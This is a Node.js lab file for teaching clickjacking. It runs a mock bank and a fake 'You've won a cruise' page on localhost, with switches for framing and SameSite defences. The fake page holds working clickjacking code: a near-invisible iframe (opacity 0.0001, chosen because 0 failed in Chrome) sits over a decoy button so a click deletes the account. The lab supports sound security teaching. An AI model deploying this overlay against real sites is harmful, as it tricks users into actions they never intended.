// The clickjacking lab for ../../04-clickjacking.md.
// Run:  npm start   (nothing to install)
// Then open http://bank.localhost:3004 and http://evil.localhost:4004

const crypto = require("node:crypto");
const { serve, cookies, form, esc, send, redirect, controls, applyControls, layout, time } = require("../common");

const BANK = "http://bank.localhost:3004";
const EVIL = "http://evil.localhost:4004";

const SCHEMA = [
  { key: "refuseFraming", label: "Refuse to be framed", help: "sends Content-Security-Policy: frame-ancestors 'none' and X-Frame-Options: DENY" },
  {
    key: "sameSite",
    label: "SameSite on the session cookie",
    options: [
      ["None", "<code>None</code>: sent inside another site's iframe too"],
      ["Lax", "<code>Lax</code>: not sent inside another site's iframe, so the framed bank shows you logged out"],
    ],
  },
];
const settings = { refuseFraming: false, sameSite: "None" };

const sessions = new Set();
const account = { deleted: null };

// Where the delete button sits on /settings. The evil page lines its decoy
// up with these numbers.
const BUTTON = { left: 40, top: 230, width: 260, height: 52 };

function bankHeaders() {
  return settings.refuseFraming ? { "content-security-policy": "frame-ancestors 'none'", "x-frame-options": "DENY" } : {};
}

function cookieHeader(id) {
  return `session=${id}; Path=/; HttpOnly; SameSite=${settings.sameSite}${settings.sameSite === "None" ? "; Secure" : ""}`;
}

function loggedIn(req) {
  return sessions.has(cookies(req).session);
}

// ---------------------------------------------------------------- the bank

// The account status, refreshed each second.
function status() {
  return account.deleted
    ? `<p class="bad">Deleted at ${account.deleted.time}.</p>
  <p class="muted">The delete request came with Sec-Fetch-Site: <b>${account.deleted.site}</b> and Sec-Fetch-Dest: <b>${account.deleted.dest}</b>.</p>
  <form method="post" action="/restore"><button>Restore the account</button></form>`
    : `<p class="ok">Active.</p>`;
}

function home(req, res) {
  const body = loggedIn(req)
    ? `<div class="card">
  <h2>Alice's account</h2>
  <div id="live">${status()}</div>
  <p><a href="/settings">Account settings</a> (this is the page the evil site puts in its iframe)</p>
  <pre>Set-Cookie: ${esc(cookieHeader("…"))}</pre>
  <form method="post" action="/logout"><button class="ghost">Log out</button></form>
</div>`
    : `<div class="card"><h2>You're logged out</h2><form method="post" action="/login"><button>Log in as Alice</button></form></div>`;
  send(res, layout({
    site: "bank",
    brand: "Mini Bank",
    origin: BANK,
    title: "Mini Bank",
    live: loggedIn(req),
    body: `${body}
<p>The attacker's site is <a href="${EVIL}" target="_blank">${EVIL}</a>.</p>
${controls(SCHEMA, settings)}`,
  }), bankHeaders());
}

// The real page with the real button. Inside the evil site's iframe, a Lax
// cookie doesn't arrive, so the same spot shows "not logged in" instead.
function settingsPage(req, res) {
  const pos = `position:absolute; left:${BUTTON.left}px; top:${BUTTON.top}px; width:${BUTTON.width}px; height:${BUTTON.height}px;`;
  const inner = loggedIn(req)
    ? `<h2>Account settings</h2><p>Signed in as Alice.</p>
<form method="post" action="/delete"><button style="${pos} background:#c5221f; font-weight:600">Delete my account</button></form>`
    : `<h2>Account settings</h2><p>Not logged in: no session cookie arrived with this request.</p>
<p style="${pos} margin:0; padding:12px; border:1px dashed #999; border-radius:6px">Not logged in</p>`;
  send(res, layout({ site: "bank", brand: "Mini Bank", origin: BANK, title: "Settings", body: inner }), bankHeaders());
}

serve("bank", 3004, async (req, res, url) => {
  if (url.pathname === "/") return home(req, res);
  if (url.pathname === "/settings") return settingsPage(req, res);
  if (url.pathname === "/live") return send(res, status());
  if (url.pathname === "/login" && req.method === "POST") {
    const id = crypto.randomBytes(12).toString("hex");
    sessions.add(id);
    return redirect(res, "/", { "set-cookie": cookieHeader(id) });
  }
  if (url.pathname === "/logout" && req.method === "POST") {
    return redirect(res, "/", { "set-cookie": "session=; Path=/; Max-Age=0" });
  }
  if (url.pathname === "/delete" && req.method === "POST") {
    if (!loggedIn(req)) return send(res, "Not logged in", bankHeaders(), 401);
    account.deleted = { time: time(), site: req.headers["sec-fetch-site"] || "-", dest: req.headers["sec-fetch-dest"] || "-" };
    return send(res, layout({ site: "bank", brand: "Mini Bank", origin: BANK, title: "Deleted", body: `<h2>Your account has been deleted.</h2>` }), bankHeaders());
  }
  if (url.pathname === "/restore" && req.method === "POST") {
    account.deleted = null;
    return redirect(res, "/");
  }
  if (url.pathname === "/controls" && req.method === "POST") {
    applyControls(SCHEMA, settings, await form(req));
    // Re-issue the cookie, so the new SameSite value applies straight away.
    const id = cookies(req).session;
    return redirect(res, "/", sessions.has(id) ? { "set-cookie": cookieHeader(id) } : {});
  }
  send(res, "Not found", bankHeaders(), 404);
});

// ---------------------------------------------------------------- evil

// The decoy sits at (DECOY.left, DECOY.top) inside the stage. The iframe is
// shifted so the bank's delete button lands exactly on top of it.
const DECOY = { left: 380, top: 300 };

serve("evil", 4004, (req, res, url) => {
  if (url.pathname !== "/") return send(res, "Not found", {}, 404);
  const frameLeft = DECOY.left - BUTTON.left;
  const frameTop = DECOY.top - BUTTON.top;
  send(res, layout({
    site: "evil",
    brand: "Totally Legit Prizes",
    origin: EVIL,
    title: "You've won a cruise!",
    headExtra: `<style>
  .stage { position:relative; height:440px; border-radius:10px; background:linear-gradient(135deg, #3b0d10, #612024); overflow:hidden; }
  .stage h2 { position:absolute; left:32px; top:32px; font-size:30px; }
  .stage p { position:absolute; left:32px; top:84px; max-width:520px; }
  .decoy { position:absolute; left:${DECOY.left}px; top:${DECOY.top}px; width:${BUTTON.width}px; height:${BUTTON.height}px; font-size:18px; font-weight:600; background:#f4b400; color:#1d0d0e; }
  /* The iframe comes after the decoy and has a higher z-index, so it's on
     top. Clicks go to whatever is on top, even when it's invisible.
     At exactly opacity:0, Chrome didn't pass the click into the other
     site's frame, so it's 0.0001: still invisible, but it gets the click. */
  iframe { position:absolute; left:${frameLeft}px; top:${frameTop}px; width:700px; height:420px; border:0; opacity:0.0001; z-index:2; }
</style>`,
    body: `
<div class="stage">
  <h2>You've won a free cruise!</h2>
  <p>Click the button below to claim it before someone else does.</p>
  <button class="decoy">Claim my prize</button>
  <iframe src="${BANK}/settings" id="frame"></iframe>
</div>
<div class="card" style="margin-top:16px">
  <label>Opacity of the bank's iframe: <input type="range" id="opacity" min="0" max="1" step="0.05" value="0"> <b id="opacity-value">0</b></label>
  <p class="muted">Drag it to the right to show the audience what's really under the button.</p>
</div>
<script>
  const slider = document.getElementById("opacity");
  slider.oninput = () => {
    document.getElementById("frame").style.opacity = Math.max(slider.value, 0.0001);
    document.getElementById("opacity-value").textContent = slider.value;
  };
</script>`,
  }));
});
